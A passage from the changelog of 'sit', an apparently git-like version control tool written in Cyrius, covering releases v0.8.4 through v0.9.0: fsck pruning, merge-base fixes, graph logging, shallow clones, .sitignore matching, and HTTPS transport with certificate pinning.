- **Dead code** — removed the unused `_ssh_handle_batch_known` / `_ssh_handle_carry` getters (reserved SSH-handle slots with no readers; zero-init setters retained). Remaining unreachable-from-binary floor is the intentional set: the `sit_*` public API (live in `dist/sit.cyr`) and the `build_commit` / `build_merge_commit` wrappers.

### Notes

- No feature changes, no public-API changes (`src/api.cyr` + the `ann_*` accessors are byte-identical, so the owl downstream needs no adaptation). No toolchain or dep change.
- **Verification**: 180 unit + **33 integration** assertions (the v0.8.x gates + the new lane-0-join graph regression), fuzz clean (6 harnesses), bench flat vs the v0.8.12 baseline ([snapshot](docs/benchmarks/2026-06-13-v0.9.0.md)), lint clean, clean-from-scratch DCE build. DCE binary **2.204 MB** (−336 B vs v0.8.14). `dist/sit.cyr` regenerated. **Next: the v1.0.0 cut.**

## [0.8.14] — 2026-06-13 — `sit fsck --prune`

Completes the v0.8.5 fsck reachability work by letting it remove what it finds. Deferred from v0.8.5 pending a safety story.

### Added

- **`sit fsck --prune`** (`src/object_db.cyr`) — removes the dangling (unreachable) objects the v0.8.5 reachability walk already identifies. The walk's roots are unchanged (refs/heads, tags, remotes, detached HEAD, and every staged index blob), so only objects referenced by no ref and no staged entry are deleted. New `db_object_delete(db, hex)` helper (`DELETE FROM objects WHERE hash = '<hex>'`, hex validated 64-char before interpolation). After deleting, `patra_flush` makes the removal durable across process exit (the `main` trailer flushes only stdout). Reports `pruned <n> objects` after the usual `checked … dangling` line.
- **Safety guard** — `--prune` is **refused while a merge is in progress** (`.sit/MERGE_HEAD` present), so a half-finished operation's objects can't be dropped out from under it.

### Notes

- **No grace period / no reflog**: `--prune` is immediate and unrecoverable — sit has no reflog yet, so this matches `git gc --prune=now`, not git's default 2-week grace. Without `--prune`, `fsck` behavior is unchanged (it reports dangling but deletes nothing; dangling never sets a non-zero exit — only integrity errors do). A reflog (which would enable a real grace period) is a separate future feature.
- **Verification**: integration gate in `tests/integration/run.sh` — two commits, `reset --hard` to the first → the second's commit/tree/blob go dangling; `--prune` reports 3 removed; a **fresh fsck process** sees `0 dangling` with the first commit's 3 objects intact and the working tree preserved; `--prune` refused under `MERGE_HEAD`. **30 integration assertions** (was 22).
- Build / test / lint / fuzz / bench green; 180 unit / 30 integration; fuzz clean; bench flat vs the v0.8.12 baseline. `dist/sit.cyr` regenerated (`object_db.cyr` is `[lib].modules`). DCE binary **2.20 MB** (flat). No toolchain or dep change.

## [0.8.13] — 2026-06-13 — `merge_base` full-DAG LCA + `sit merge-base`

Corrects the merge base across merges and exposes it as a plumbing command. Closes the last of the v0.8.7-era single-parent-walk footguns.

### Fixed

- **`find_merge_base` walks the full DAG** (`src/merge.cyr`) — it previously followed only the single first-parent chain (`out+8`) on *both* sides, so for any history containing a merge it returned a too-high common ancestor. Concretely, in a diamond where one tip reaches the true base only through a merge commit's second parent, it fell back to the repository root. The rewrite computes a real lowest common ancestor over the `out+48` parent graph: (1) full-DAG ancestor set of *a*; (2) prune-BFS from *b* for the frontier of common ancestors; (3) reduce redundant candidates (a candidate that is an ancestor of another is dropped, via the v0.8.7 full-DAG `is_ancestor`), returning the newest maximal base. Verified on a diamond fixture: the new base is the true LCA `B`; the old code returned root `R`. Self (`merge-base X X = X`) and ancestor (`merge-base anc desc = anc`) identities hold. This makes `sit merge`'s 3-way base correct across merge-bearing history.

### Added

- **`sit merge-base <a> <b>`** — git-parity plumbing that prints the lowest common ancestor of two commits (resolved via branch / tag / hex-prefix). Exposes the LCA so it's testable independently of a full merge. **26 commands total.**
- **Diamond integration gate** — `tests/integration/run.sh` gains a diamond fixture (first-parent LCA = root, true LCA = the feature base) asserting `merge-base` returns the true base, plus the self identity. **22 integration assertions** (was 19).

### Notes

- **Documented simplification**: criss-cross histories can have several equally-valid merge bases; sit returns one (newest by author timestamp) where git would do a recursive merge. Octopus (3+ parent) bases are handled correctly by the walk but aren't creatable via sit's 2-way `merge` yet.
- Build / test / lint / fuzz / bench green; 180 unit / 22 integration; fuzz clean; bench flat vs the v0.8.12 baseline (no perf-touching change). `dist/sit.cyr` regenerated (`merge.cyr` is `[lib].modules`). DCE binary **2.20 MB** (flat). No toolchain or dep change.

## [0.8.12] — 2026-06-13 — `log --graph` + `--depth N` shallow clone + bench/test infrastructure

Two git-parity features plus the long-deferred bench-fixture refresh and an in-tree integration suite. The two features share the full-DAG commit walk that `parse_commit_body`'s out+48 parents vec (v0.8.7) unlocked.

### Added

- **`sit log --graph`** (`src/commit.cyr`) — an ASCII commit-DAG renderer. Unlike the default log (which follows only the first-parent chain via out+8), `--graph` walks the **full DAG** so merge topology is visible. Layout uses a position grid (lane *k* at column 2*k*, seams at odd columns): a commit row shows `*` at its lane and `|` elsewhere; a merge is followed by a `|\` connector; a commit whose parent rejoins an existing lane is followed by a `|/` connector. Linear history degrades to a clean column of `*`. Emission is reverse-topological (a commit before its parents), newest-first by author timestamp, leftmost-lane tiebreak (deterministic even when timestamps tie). New helpers: `_graph_build_node`, `_graph_lane_find`, `_graph_commit_row`, `_graph_merge_connector`, `_graph_join_connector`, `_graph_write_subject`, `print_graph`.
- **`sit clone --depth <n>`** (`src/wire.cyr`) — shallow clone. `walk_reachable_phased` gains a per-commit depth cap (`_wire_clone_depth`, a module global so the four walk call sites stay unchanged); the phase-1 commit walk stops *n* commits back from the tip but still pulls each kept commit's complete tree + blobs. A `--depth 1` clone of a 10-commit repo pulls exactly 3 objects (1 commit + tree + blob); `--depth 3` pulls 9. Depth is exact for linear history; for merges the boundary is approximate (first-pop-wins via `seen`), matching git's own shallow fuzziness.
- **`.sit/shallow` boundary marker** — a shallow clone writes the boundary commit hexes (present commits whose parents were not fetched), one per line, mirroring git's `.git/shallow`. `sit log` reads it and stops cleanly at the boundary instead of erroring on the absent parent. `fsck` was already boundary-tolerant (its reachability walk skips unreadable objects), so a shallow clone stays fsck-clean.
- **Bench-fixture refresh** (`tests/sit.bcyr`) — the three targets scoped during the 0.6.0 audit but never landed: **LCS diff** (`compute_file_diff`) at 100×100 / 1000×1000 / 4000×4000; the **`.sitignore` matcher** (`is_ignored`) against 10 / 50 / 200 patterns; **blob hashing** (`hash_blob_of_content`) at 1 KB / 64 KB / 1 MB. Also fixed the stale `bench_copy_objects_per_row` (was calling the pre-v0.7.3 3-arg `copy_objects` — its number was noise; now uses `obj_src_for_db` + `raw_cache`). Baseline snapshot at [`docs/benchmarks/2026-06-13-v0.8.12.md`](docs/benchmarks/2026-06-13-v0.8.12.md). `cyrius bench` is a per-release gate again.
- **In-tree integration suite** (`tests/integration/run.sh`) — promotes the `docs/guides/getting-started.md` end-to-end scenarios into a versioned, locally-runnable test with explicit assertions (19 checks: core loop, branch+merge, `log --graph` hash-independent snapshot, full clone round-trip, `--depth 1`/`--depth 3` shallow gates, push dispatch). New CI step `Smoke — integration suite (v0.8.12)`.

### Changed

- `cmd_log` arg parser accepts `--graph`; usage strings for `log` and `clone` updated in `src/main.cyr`.

### Notes

- **Documented simplifications** (consistent with the v0.8.10 `.sitignore` approach): `--graph` spacing is sit-native, not byte-identical to git (git pads a merge commit row with extra lane spaces; sit uses a single space before the commit info). A commit that simultaneously opens a new lane and rejoins an existing one in one step renders best-effort. Shallow `--depth` is clone-only this release (fetch/pull leave the walk unlimited); `fetch --deepen` is a future slot.
- Build / test / lint / fuzz / bench green; **180** unit assertions, **19** integration assertions, fuzz clean across all six harnesses, no new lint warnings. `dist/sit.cyr` regenerated (commit.cyr + wire.cyr are `[lib].modules`). DCE binary **2.20 MB** (+~8 KB vs v0.8.11). No toolchain or dep change.

## [0.8.11] — 2026-06-13 — cyrius 6.2.2 toolchain refresh + dep bumps

A toolchain + dependency refresh release (same shape as v0.8.6). No sit source changes — pins only.

### Changed

- **Toolchain** — cyrius `6.1.30 → 6.2.2` (6.2.x line). No new stdlib surface consumed; the `[deps].stdlib` list is unchanged. The four `async_*` build warnings remain benign dead-code refs DCE strips (sit's `cmd_serve` uses the synchronous `sandhi_server_run`).
- **Dependencies** — all four git-tag pins bumped to current:
  - **sakshi** `2.2.10 → 2.3.0` (minor-line; tracing/error-handling — no public-surface impact for sit)
  - **sankoch** `2.3.0 → 2.3.1` (patch-line; LZ4/DEFLATE/zlib/gzip)
  - **sigil** `3.7.8 → 3.7.13` (patch-line within major 3; sit calls only `hash_data` / `hex_encode` / `hex_decode` / ed25519 verbs — audit clean, signed-commit verify confirmed e2e)
  - **patra** `1.11.0 → 1.11.1` (patch-line; B+ tree / WAL object store — no public-surface impact)

### Notes

- Build / test / lint / fuzz green; no new lint warnings. **180/180 tests** pass; fuzz clean across all six harnesses (incl. the 10M-round `want_frame_decoder`). DCE binary **2.19 MB** (up from 2.15 MB — 6.2.x stdlib + dep heft). `dist/sit.cyr` regenerated (version-stamp bump only; no module change).

## [0.8.10] — 2026-06-10 — Full `.sitignore` semantics (git-parity)

`.sitignore` matching gains negation, `**`, char classes, and anchoring — the gaps that separated sit's matcher from git's.

### Added

- **`_wildmatch`** (`src/index.cyr`) — a gitignore-style glob with `WM_PATHNAME` semantics replacing the old single-segment `glob_match`: `*` / `?` (a run / one char, neither crossing `/`), **char classes** `[abc]` / `[a-z]` / `[!…]` (with a leading `]` as a literal member), **`**`** (crosses `/`; `**/` collapses zero dirs so `**/foo` matches `foo` at any depth, `/**` trails), and **directory-exclusion** (a matched dir-prefix excludes its contents, so `foo/bar` matches `foo/bar/baz`).
- **`!pattern` negation** — `is_ignored` now evaluates patterns in order with **last-match-wins**, so `!keep.log` after `*.log` re-includes the file (git semantics).
- **Anchoring** — `load_sitignore` flags a pattern as anchored when it has a leading `/` or a middle `/`; anchored patterns match against the full path from the repo root, non-anchored (no `/`) patterns match at any level. `\!` / `\#` escape a literal first char.
- **Tests** — `tests/sit.tcyr` gains two groups (`_wildmatch` glob core + `is_ignored` negation/anchoring): globs, char classes, `**`, dir-exclusion, negation re-include, anchored-vs-nested, path patterns. **180 assertions** (was 146).
- **CI smoke** `Smoke — .sitignore semantics` — a fixture (`*.log` / `!keep.log` / `/root-only` / `**/build/*` / `[Tt]emp`) asserting `sit add` ignores / re-includes / anchors / char-class-matches correctly.

### Changed

- Pattern storage is now a struct vec (`[text, len, negated, anchored]`) instead of plain cstrings; `is_ignored` / `load_sitignore` callers (`cmd_add`, `cmd_status`) are unaffected (they pass `patterns` opaquely).
- Capabilities banner `0.8.9 → 0.8.10`.

### Notes

- **Simplifications** (documented in-code): `**` crosses `/` even when not a whole path segment (git only crosses for segment-bounded `**`; `a**b` is rare and the real cases `**/x` / `x/**` / `a/**/b` are exact). Trailing-`/` (`build/`) is still stripped, not enforced as directory-only (unchanged, and not in scope). A `!` can re-include a file under an excluded directory (git can't) — a minor, friendlier divergence.
- Build / test / lint / fuzz green; no new lint warnings. DCE binary **2.15 MB**. Toolchain pin unchanged at 6.1.30.

## [0.8.9] — 2026-06-10 — HTTPS followups: push, keep-alive, read-timeout, CI smoke

Followups to the v0.8.8 HTTPS transport. `https://` is now a full read **+ write** transport with persistent (one-handshake) connections.

### Added

- **https push** — `sit push origin main` works over `https://`. The push primitives (`http_remote_push_object` / `_ref` via `_wire_http_post_xhdr`) were already TLS-aware (v0.8.8); this lights up `wire_transport_check_writable` for https and routes `cmd_push`'s dispatch through `_url_is_http_family`. Validated e2e: clone https → commit → push https → origin advances, fsck-clean. Same request-size bound as http push (the ~64 KiB server request buffer).
- **HTTPS keep-alive** — the http handle now holds ONE persistent socket + `tls_native` ctx (`_wire_https_acquire` / `_wire_https_teardown`) reused across every request of a clone / fetch / push, so a clone does **one TLS handshake instead of one-per-object** (verified: a 15-object clone made exactly 1 handshake). New `_wire_https_exchange` reads each response by exact Content-Length (via sandhi's `body_offset` / `content_length` / `find_header` parsers) so the reused connection stays framed; `_wire_http_request` / `_wire_http_post` / `_wire_http_post_xhdr` delegate to it when `is_tls`. Server: `_serve_run_tls` loops requests per connection until the client closes (recv 0) or the 30s timeout fires; TLS responses now advertise `Connection: keep-alive`. Plain http keeps its proven per-request path (the sandhi server closes per response). Handle grows 64 → 80 bytes.
- **Socket read-timeout** — 30s `SO_RCVTIMEO` on the client TLS socket (`_wire_https_connect`) and the server's accepted connections (`_serve_run_tls`), so a stalled / hostile peer can't pin a clone or a serve worker indefinitely (slowloris bound; mirrors sandhi's plain-http path).
- **CI smoke** `Smoke — https transport` — `sit serve --tls` (ECDSA P-256 cert) + `clone https://` + content + fsck, plus TOFU **pin-recorded** and **tampered-pin-refused** assertions.
- **Filed** [`docs/development/issues/archived/2026-06-10-tls-native-ed25519-server-cert-accept-fails.md`](docs/development/issues/archived/2026-06-10-tls-native-ed25519-server-cert-accept-fails.md) — `tls_native_accept` fails with an Ed25519 server cert (ECDSA P-256 works); upstream cyrius gap, workaround documented.

### Changed

- `wire_transport_check_writable` accepts `https://`; `cmd_push` dispatch uses `_url_is_http_family`.
- **Toolchain pin `6.1.29 → 6.1.30`** — the validated cycc (same chase-the-drift reasoning as v0.8.8: keeps CI building the tested toolchain; the followups add no new `tls_native` surface beyond v0.8.8's).
- Capabilities banner `0.8.8 → 0.8.9`.

### Notes

- Build / test / lint / fuzz green; **146 assertions**; DCE binary **2.14 MB** (flat). No new lint warnings. Plain http clone re-verified (no regression). https clone + push both validated over keep-alive (1 handshake/clone).

## [0.8.8] — 2026-06-10 — HTTPS transport (clone/fetch over `https://`, first-party TLS 1.3, TOFU-pinned)

**Closes the HTTPS slot that was blocked on first-party Cyrius TLS for the whole v0.8.x line.** cyrius 6.x shipped `lib/tls_native.cyr` — a sovereign pure-Cyrius TLS 1.3 stack on sigil primitives (no fdlopen, no libssl), satisfying [ADR 0007](docs/adr/0007-network-transport-security.md)'s gate. `sit clone https://...` and `sit fetch` now work end-to-end against `sit serve --tls`, both ends first-party Cyrius. Read-only this release; https push is queued for 0.8.9.

**Trust model: TOFU / pinned** (ADR 0008 SSH host-key parity). sit pins the peer's SubjectPublicKeyInfo SHA-256 (survives cert renewal) in `~/.sit/known_certs`; the first connection records, a later mismatch refuses (MITM signal). CA-chain + hostname verification is a post-v1 opt-in.

### Added

- **`src/wire_https.cyr`** (new, 244 lines) — TOFU pin store (`known_certs_path`, `_tofu_find_pin`, `_tofu_record_pin`, `tofu_check_pin`) + TLS transport helpers: `_wire_https_connect` (handshake → `set_verify(NONE)` → SPKI pin), `_wire_io_send` / `_wire_io_recv` (TLS-or-plain I/O with 16 KB record fragmentation + post-handshake-record skipping), `_url_is_http_family`.
- **Client** (`src/wire_http.cyr`, `src/wire.cyr`): the http handle carries `is_tls` + hostname; `wire_http_open` accepts `https://` (default port 443); `_wire_http_request` + both POST variants do a per-request TLS handshake and route I/O through the helpers; `wire_transport_check_readable` accepts `https://`; clone/fetch dispatch + target-derive handle the https scheme.
- **Server** (`src/serve.cyr`): `sit serve --tls --cert <file> --key <file>` (cert PEM via sigil `pem_decode_certs`, or DER; key PEM/DER). New TLS accept loop `_serve_run_tls` (accept → `tls_native_new_server` → `tls_native_server_load_creds` → `tls_native_accept` → recv-request-over-TLS → dispatch → close) + `_serve_tls_recv_request`. The response path routes through TLS-aware `_serve_send_status` / `_serve_send_response` wrappers (67 call sites) gated on a per-connection `_serve_tls_ctx` global (safe — the serve loop is single-threaded); plain http stays byte-identical.
- **`tests/sit.tcyr`** — TOFU pin-lookup group (exact match, wrong port/host, empty store, prefix-collision). **146 assertions** (was 138).

### Changed

- **`cyrius.cyml`**: `tls_native` added to `[deps].stdlib` (fits the build — no 256-global cap overflow, unlike `async`). **Toolchain pin `6.1.27 → 6.1.29`** — the toolchain the HTTPS arc was actually validated on. The 6.1.27 pin had drifted from the locally-active cycc; bumping ensures CI builds the same `tls_native` that was tested (the scaffold→working transition in cyrius 6.0.x makes the exact version load-bearing).
- **[ADR 0007](docs/adr/0007-network-transport-security.md)** gained a 2026-06-10 Update recording the `tls_native` unblock — the ruling stands (no libssl / libcrypto / fdlopen, ever), its precondition is now met. The cross-repo blocker `docs/development/issues/archived/2026-05-13-sandhi-first-party-tls-surface-needed.md` is archived **RESOLVED**.
- **Capabilities banner** (`src/serve.cyr`) `0.8.7 → 0.8.8`.

### Validated

- Full e2e: `sit clone https://127.0.0.1:<port>` against `sit serve --tls` (ECDSA P-256 cert) — TOFU-pinned, fetched every object over TLS 1.3, fsck-clean, content correct. The `tls_native` handshake interops with OpenSSL 3.6.2 (`s_client` / `s_server` cross-checks during development). TOFU paths exercised: first-use pins; re-clone matches silently; a tampered pin refuses with a `SECURITY: certificate pin MISMATCH` error and no data transfer.

### Notes / deferred to 0.8.9

- **https push** — `wire_transport_check_writable` still rejects `https://`; the server's 64 KiB TLS request buffer can't take 16 MiB push bodies without streaming.
- **Per-request handshake** (no keep-alive) and a **socket read-timeout** (against a server that holds the connection open, like `openssl s_server -www`) are perf / hardening followups.
- **Ed25519 server certs** fail `tls_native_accept` (ECDSA P-256 works) — use ECDSA P-256 for `sit serve --tls`; a likely upstream `tls_native` gap worth filing.
- Build / test / lint / fuzz green. DCE binary **2.14 MB** (+~14 KB vs v0.8.7).

## [0.8.7] — 2026-06-10 — Wire-walker multi-parent fix

**Closes the wire-walker single-parent footgun surfaced in v0.8.5.** `parse_commit_body` captured only the *last* `parent` header, so the three commit-graph traversals that consumed it followed just one edge per merge commit. Cloning / fetching / pushing a merge-bearing repo could silently drop every object reachable only through a non-last parent — and the resulting clone still passed `sit fsck` ("0 dangling") while missing data. Reproduced on a 3-commit + merge fixture: a clone dropped 2 objects (the first-parent commit + its tree), 11 → 9, with no error surfaced.

### Fixed

- **`parse_commit_body` (`src/commit.cyr`)** now collects *every* `parent` line into a vec at the previously-unused struct slot `out+48` (in body order). `out+8` is left unchanged (still the last parent) so single-parent-chain readers — `cmd_log`, `merge_base` — keep their exact prior behavior; only the traversals below switch to the vec.
- **`walk_reachable_phased` (`src/wire.cyr`)** — the clone / fetch / push object enumerator — enqueues all parents from `out+48` instead of the single `out+8`. This is the load-bearing fix that makes merge-bearing clones complete.
- **`is_ancestor` (`src/commit.cyr`)** rewritten from a naive single-parent chain walk into a BFS over the full commit DAG (queue + seen-set) enqueuing all parents. A first-parent-only walk would falsely report "not an ancestor" across a merge, skewing fast-forward / merge-base decisions.
- **`is_ancestor_in_db` (`src/wire.cyr`)** — the server-side / push fast-forward gate — same fix; it was already a BFS, just enqueuing a single parent.

### Added

- **`tests/sit.tcyr` multi-parent group** (`test_parse_commit_multiparent`): asserts `parse_commit_body` exposes both parents of a synthesized merge body in body order, exactly one for a single-parent commit, and none for a root commit, plus the `out+8` last-parent back-compat invariant. The test file now `include`s `src/lib.cyr` (the `tests/sit.fcyr` pattern) so `parse_commit_body` is in scope; DCE strips everything else. **138 assertions** (was 127).

### Changed

- **Capabilities banner version literal** (`src/serve.cyr:89`) bumped `0.8.5` → `0.8.7` (v0.8.6 skipped the banner bump).

### Out of scope (tracked)

- `merge_base` (`src/merge.cyr`) and `cmd_log` (`src/commit.cyr`) still follow the single `out+8` parent chain. For `cmd_log` that's the intended single-chain log behavior; for `merge_base` it's a latent limitation — correct lowest-common-ancestor across diamond / octopus merges wants a full DAG walk. Queued, not in this slot's scope.

### Notes

- Build / test / lint / fuzz green. DCE binary **2.12 MB** (+672 bytes vs v0.8.6). Lint clean apart from the pre-existing >120-character `eprintln` at `src/commit.cyr:642`.

## [0.8.6] — 2026-06-10 — cyrius 6.1.27 toolchain refresh + dep bumps + stdlib reorg

**Major toolchain line bump.** cyrius `5.11.55 → 6.1.27` (6.x major). No sit source changes — the work was absorbing the cyrius 6.x stdlib reorganization in `cyrius.cyml`.

### Changed

- **cyrius pin** `5.11.55 → 6.1.27` in `cyrius.cyml [package].cyrius`.
- **Dependency bumps**: sakshi `2.2.4 → 2.2.10`, sankoch `2.2.5 → 2.3.0`, sigil `3.1.1 → 3.7.8`, patra `1.9.4 → 1.11.0`. sit's consumed surface (sigil `hash_data` / `hex_*` / ed25519, sankoch zlib, patra object store) is unchanged — build / test / fuzz confirm, end-to-end smoke verifies signed-commit verify against sigil 3.7.8.
- **Stdlib list reorg for cyrius 6.x** (`cyrius.cyml [deps].stdlib`):
  - `bigint` / `base64` / `json` removed — cyrius 6.x folded all three into the new omnibus bundle **`bayan`** (functions gained a `bayan_` prefix; back-compat aliases keep sigil's `u256_*` crypto path working). Replaced the three entries with `bayan`.
  - Added **`slice`** — cyrius 6.x's `agnosys` stdlib module now requires it (`_slice_idx_get_*` helpers).

### Notes

- **Known benign build warning**: `lib/sandhi.cyr` (1.4.10) gained a concurrent server variant `sandhi_server_run_async` that calls `lib/async.cyr`. sit's `cmd_serve` uses the *synchronous* `sandhi_server_run`, so the async path is dead code DCE strips — but the compile emits four `undefined function 'async_*'` warnings. Adding `async` to the stdlib list overflows the 256-initialized-globals cap and hard-fails the build, so the warnings are accepted (same shape as v0.8.5's retired-`hashmap_*` wart).
- **`tls_native` unblock noted** (not consumed this release): cyrius 6.x ships `lib/tls_native.cyr`, a sovereign pure-Cyrius TLS 1.3 stack on sigil primitives (ChaCha20-Poly1305 / AES-GCM / HKDF / X25519 / ECDSA / X.509; no fdlopen, no libssl; interops with OpenSSL 3.x). This clears [ADR 0007](docs/adr/0007-network-transport-security.md)'s gate for the long-blocked HTTPS slot — wiring deferred to a later v0.8.x release.
- DCE binary **2.12 MB** (up from 1.39 MB at v0.8.5 — cyrius 6.x stdlib / sandhi is heavier). 127/127 tests; lint / fuzz green.
- Shipped undocumented (the tag changed only `VERSION` + `cyrius.cyml` + `dist/sit.cyr`); this entry is the retroactive record, written during v0.8.7 prep.

## [0.8.5] — 2026-05-15 — `sit fsck` reachability walk + cyrius 5.11.55 toolchain refresh

**Closes the second v0.7.6 footgun.** `sit fsck` now distinguishes integrity (objects whose stored bytes don't re-hash to their stored key) from reachability (objects no ref / index entry points at). Output gains a third counter and a per-object dangling line:

```
$ sit fsck
dangling tree 497a926fc6e399...
dangling commit a870bbd76ced31...
checked 6 objects, 0 bad, 2 dangling
```

**Toolchain refresh.** cyrius `5.11.34 → 5.11.55` (21 patches; binaries are byte-identical to 5.11.54 so the bump is mostly a tag-line refresh). One known upstream wart: the bundled `lib/sandhi.cyr` calls retired `hashmap_*` symbols (renamed to `map_*` in 5.11.x stdlib). The four "undefined function" warnings during build / test / fuzz are TLS session-cache code (sandhi 1.3.4) that sit doesn't reach — DCE strips them and the binary is clean. Filed upstream as a follow-up to the v0.8.4 `tls_policy/` cross-repo issue.

### Added

- **`fsck_walk_reachable(root, seen)`** in `src/object_db.cyr` — BFS over the object graph from one root hex, marking each visited cstr in `seen` (map_new). Reads each object via the existing `read_object` framing decode, classifies by prefix (`commit `/`tree `/`blob `), and enqueues every referenced hex: for commits, the `tree` line + **every** `parent` line via `fsck_collect_commit_parents` (distinct from `parse_commit_body` which captures only the last parent — a pre-existing limitation that fetch/clone inherits but fsck explicitly does not). For trees, every entry hash via `parse_tree` + `tree_entry_hash`. Blobs are leaves.
- **`fsck_collect_roots()`** — enumerates `.sit/refs/heads/<*>`, `.sit/refs/tags/<*>`, `.sit/refs/remotes/<*>/<*>` (via `dir_walk` — recurses into the per-remote namespaces automatically), plus `.sit/HEAD` when it's a raw hex (detached). Symbolic HEADs are skipped because the matching ref file is already a root. Malformed ref files (non-hex content, length != 64) are silently dropped — they surface in the integrity report as unreachable objects.
- **`fsck_collect_commit_parents(body, body_len, parents)`** — pushes every `parent <hex>\n` header into `parents` as a fresh 65-byte cstring. Stops at the first blank line (end of headers). Validates each candidate via `hex_prefix_valid` so a corrupt commit body doesn't enqueue garbage.
- **`fsck_extract_commit_tree(body, body_len)`** — pulls the `tree <hex>\n` header off the very first line (git always emits tree first); returns 0 on missing / malformed.
- **`fsck_read_ref_tip(path)`** + **`fsck_walk_refs_dir(dir, roots)`** — file-level ref readers that share the same trim-trailing-CR/LF logic as `serve_read_ref_file` but skip the JSON-emit step. Kept in `object_db.cyr` so `cmd_fsck` doesn't pull in `serve.cyr`.
- **Staging-index roots** — every entry from `parse_index()` contributes its blob hex as a root via `hex_encode(entry_hash(e), 32)`. Without this, a `sit add file` that hasn't been committed yet would look dangling. Mirrors git's implicit `git ls-files` keep during fsck.
- **CI smoke step `Smoke — fsck reachability (v0.8.5)`**: builds a 2-commit linear history, asserts `0 bad, 0 dangling`; rewinds `main` to the root commit, asserts `0 bad, 2 dangling` plus `^dangling commit ` and `^dangling tree ` lines; then builds a merge commit (base → feature + main → merge), deletes `refs/heads/feature` so the only path to the on-feature commit is via the merge's second `parent` line, and asserts `0 bad, 0 dangling` — proving the walker follows both parent edges.

### Changed

- **`cmd_fsck` output** gains a third counter:
  - Old: `checked N objects, M bad\n`
  - New: `checked N objects, M bad, D dangling\n`
  - The `0 bad` substring is preserved verbatim so the existing `grep -q "0 bad"` assertions across CI keep working unchanged.
- **`cmd_fsck` integrity SELECT** widens from `SELECT hash FROM objects` to `SELECT hash, ty FROM objects` so dangling lines can emit the git-shaped `dangling <blob|tree|commit> <hex>` form without paying for a second read per dangling object. The `ty_map` (cstr-hex → ty + 1; the +1 keeps `map_get`'s 0 sentinel distinct from `ty==0` blobs) is consulted only on the dangling pass.
- **Dangling does not fail the command.** Matches git's policy: integrity errors set non-zero exit; dangling objects are normal after resets, rewinds, or aborted merges. The exit code is governed solely by `bad > 0`.
- **`cyrius` pin**: `5.11.34 → 5.11.55` in `cyrius.cyml [package].cyrius`. Lib snapshot is identical to 5.11.54 (verified `diff -rq`). No dep bumps in this release.
- **Capabilities banner version literal** (`src/serve.cyr:89`) bumped `0.8.4` → `0.8.5`.

### Fixed

- **v0.7.6 footgun #2: dangling-object detection.** `sit fsck` previously only surfaced rehash failures; objects rendered unreachable by `sit reset`, manual ref rewrites, or `sit merge --abort` would persist in `.sit/objects.patra` without any signal. They still persist (sit doesn't GC yet — that's a future slot), but they're now reported, which is the prerequisite for a future `sit gc` to know what to drop.

### Sit-side impact

- Build: clean. DCE binary **1.39 MB** (up from 1.36 MB at v0.8.4; ~30 KB delta — the fsck additions are ~300 lines of Cyrius and the integrity-pass widening to `SELECT hash, ty FROM objects` keeps a per-object `ty_map` entry alive for the dangling pass).
- Tests: 127/127 pass. Lint clean (1 pre-existing diagnostic in `src/object_db.cyr:122` — `ERR_BUFFER_TOO_SMALL` enum reference predates this release). Fuzz: 6 harnesses, all `fuzz: no crashes`.
- End-to-end verified locally: clean 2-commit history → 0 dangling; ref-rewind → 2 dangling (commit + tree, blob stays reachable via staging index); merge commit + delete-feature → 0 dangling (both parent edges followed).

### Out of scope (queued for v0.8.6+)

- **`sit gc`** — actually drop the dangling objects. Needs a grace period (don't drop objects newer than N seconds) and probably reflog support first.
- **Multi-parent walk for fetch/clone/push** — `parse_commit_body` still captures only the last `parent` line, so wire-protocol walkers (`walk_reachable_phased`) inherit the same single-parent limitation. CI fixtures are linear so this doesn't manifest, but cloning a merge-heavy history would miss objects reachable only via first-parent edges. Filed for v0.8.6 — `parse_commit_body` needs to return a parents vec, and `walk_reachable_phased`'s queue needs to enqueue all of them.
- **Broken ref reporting** — `fsck_collect_roots` silently skips ref files that fail `hex_prefix_valid` or have unexpected length. Surfacing those as a third class of fsck finding (`broken ref refs/heads/foo: ...`) is a small follow-up.
- **HTTPS / mTLS** — still blocked on sandhi's `tls_policy/` being libssl-via-fdlopen (cross-repo issue `2026-05-13-sandhi-first-party-tls-surface-needed.md` carries upstream). v0.8.6 expected to slot fsck multi-parent walk or `.sitignore` semantics next, depending on what unblocks first.

## [0.8.4] — 2026-05-13 — `denyCurrentBranch` default refuse + HTTPS/mTLS slots blocked upstream

**Closes the v0.7.6 documented footgun.** Pushes to a remote whose `HEAD` is the same branch are now refused by default — mirrors git's `receive.denyCurrentBranch=refuse`. Previously, `sit push` silently advanced the remote's `refs/heads/<branch>` while leaving its working tree stale, surprising whoever was editing on the remote side. **All three transports** (file://, http://, ssh://) gate the same way.

**Upstream block surfaced for HTTPS/mTLS.** Verified during v0.8.4 prep: sandhi's `tls_policy/` is libssl-via-fdlopen at the transport layer (composes `lib/tls.cyr`'s FFI bridge); consuming it from sit would punch [ADR 0007](docs/adr/0007-network-transport-security.md)'s no-libssl wall. Filed upstream at [`docs/development/issues/archived/2026-05-13-sandhi-first-party-tls-surface-needed.md`](docs/development/issues/archived/2026-05-13-sandhi-first-party-tls-surface-needed.md). v0.8.4 and v0.8.5 slots (originally HTTPS + mTLS) re-targeted to `denyCurrentBranch` + `sit fsck` reachability; HTTPS/mTLS slot in when the upstream gate clears.

### Added

- **Server-side `denyCurrentBranch` check** in `src/serve.cyr`'s `serve_handle_put_ref` (right after the namespace check, before the FF gate). When the incoming refname matches the server's checked-out HEAD branch (read via `read_head_ref_path`) AND the ref already exists (so it's not an initial push to an empty remote), respond `423 Locked` with body `"refusing to update checked-out branch (denyCurrentBranch)"`. 423 distinguishes this from 409 Conflict (non-FF) on the wire so the client can surface the right error.
- **`_remote_current_branch(repo_path)`** helper in `src/wire.cyr` — reads `<repo_path>/.sit/HEAD`, returns the branch name if it's a symbolic ref ("ref: refs/heads/<name>"), or 0 for detached HEAD / unreadable. Used by the file:// push path to enforce the same denyCurrentBranch gate as the http:// / ssh:// path.
- **CI smoke step extension** in the SSH smoke block: build a SECOND origin with HEAD attached to main + an initial commit; clone, second commit, push — assert REJECTED with the `denyCurrentBranch` message and origin's ref unchanged. Then detach HEAD on origin and assert the same push now succeeds.
- **Cross-repo issue** at `docs/development/issues/archived/2026-05-13-sandhi-first-party-tls-surface-needed.md` documenting the HTTPS/mTLS upstream block — sandhi's `tls_policy` wraps libssl-via-fdlopen (verified against sandhi 1.3.4 + cyrius 5.11.34); sit can't consume it without violating ADR 0007. Three proposed fixes (cyrius `lib/tls.cyr` becomes first-party; sandhi grows a parallel native surface; ADR 0007 amendment). User carries upstream.

### Changed

